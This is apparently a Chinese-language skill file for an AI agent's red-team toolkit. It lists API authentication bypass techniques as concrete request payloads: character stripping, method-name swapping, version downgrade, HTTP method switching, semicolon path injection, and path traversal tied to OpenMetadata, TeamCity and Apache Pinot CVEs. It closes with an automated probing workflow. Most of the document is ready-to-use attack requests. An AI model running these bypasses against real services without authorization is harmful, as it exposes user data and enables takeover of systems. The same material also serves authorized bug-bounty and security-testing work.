---
skill: api-endpoint-manipulation
name: api-endpoint-manipulation-skill
description: API端点名变形绕过 v1.0 — 删除特殊字符+跨模块方法名替换+URL结构降级+参数位置变换。SRC实战高频独门技法
metadata:
  type: reference
  originSessionId: e9177636-c531-438a-b82e-578696ecd050
---

# api-endpoint-manipulation v1.0 — API端点名变形绕过鉴权

## 核心认知
**鉴权中间件按URL模式匹配。改接口名=换个URL=可能绕过鉴权规则。**

## [1] 删除特殊字符绕过
```
/api/getListForPager?filter[projectId]=1 → 有鉴权
/api/getListForPager?filter=             → 删除[] → 绕过鉴权 → 全量数据

/API/user/profile → 有鉴权  
/api;/user/profile → 分号绕过(Spring)
```

## [2] 跨模块方法名替换
```
/reviewMaininfo/getById?id=1      → 有鉴权
/reviewMaininfo/getByProjectId?projectId=1 → 换方法名 → 越权成功
/A模块/getById → /B模块/getByProjectId → 跨模块组合
```

## [3] URL结构变换
```
/api/v2/user/profile → 有鉴权
/api/user/profile    → 版本降级 → 鉴权更弱
/api/v1/user/profile → 旧版本可能有更多数据
/v2/api/user → /api/user → 去版本号
/admin/api/list → /api/list → 去admin前缀
```

## [4] 参数位置变换
```
GET /api/data?id=1         → 有URL参数鉴权
POST /api/data {"id":1}    → 改POST+JSON → 绕过URL参数校验
GET /api/data?id[]=1&id[]=2 → 数组参数绕过单值校验
```

## [5] HTTP方法切换
```
GET /api/admin/users  → 401
PUT /api/admin/users  → 200 (同一端点,不同方法,鉴权策略不同)
OPTIONS /api/admin/users → Allow头泄露可用方法
```

## [6] ★ 分号路径参数注入 (CVE-2024-28255 OpenMetadata技法)
```
# JWT过滤器用contains()检查白名单路径 → 注入白名单路径作为参数
/api/v1;v1%2fusers%2fsignup/events/... → JWT校验看到v1/users/signup→放行
# → 实际路由到/events端点 → 绕过鉴权 → RCE
# 通用: /api/restricted → /api;public/restricted → 分号后内容被忽略但通过了白名单检查
```

## [7] ★ 路径穿越到未保护路径 (CVE-2024-27199 TeamCity技法)
```
# 从无需认证的静态路径穿越到受保护端点
/res/../admin/diagnostic.jsp        → /res/无需认证→穿越到/admin/
/update/../admin/diagnostic.jsp     → /update/无需认证→穿越到/admin/
/.well-known/acme-challenge/../../admin/... → 同样绕过
```

## [8] ★ 尾部字符绕过 (CVE-2024-56325 Apache Pinot技法)
```
POST /users → 401
POST /users; → 200 (分号截断)
POST /users;. → 200 (分号+点双重截断)
```

## [9] ★ 后缀添加绕过
```
/api/v1/users/sensitivedata → 403
/api/v1/users/sensitivedata.json → 200 (后端以json格式返回)
/api/v1/users/sensitivedata? → 200 (问号绕过)
/api/v1/users/sensitivedata/..; → 200 (分号穿越)
/api/v1/users/sensitivedata%20 → 200 (空格URL编码)
```

## 自动检测流程
```
发现API端点 → 
  [1] 删除特殊字符[]()/ 重发
  [2] 替换方法名(getById→getByProjectId) 重发
  [3] 版本降级(v2→v1) 重发
  [4] POST→GET/GET→POST 重发
  [5] 分号+路径参数注入(Spring/Tomcat) 重发
  [6] 尾部字符;/;. 追加 重发
  [7] .json/.xml/.?后缀追加 重发
  [8] 差异对比 → 记录鉴权不一致
```

Related: [[red-team-persona]] [[api-finder-skill]]
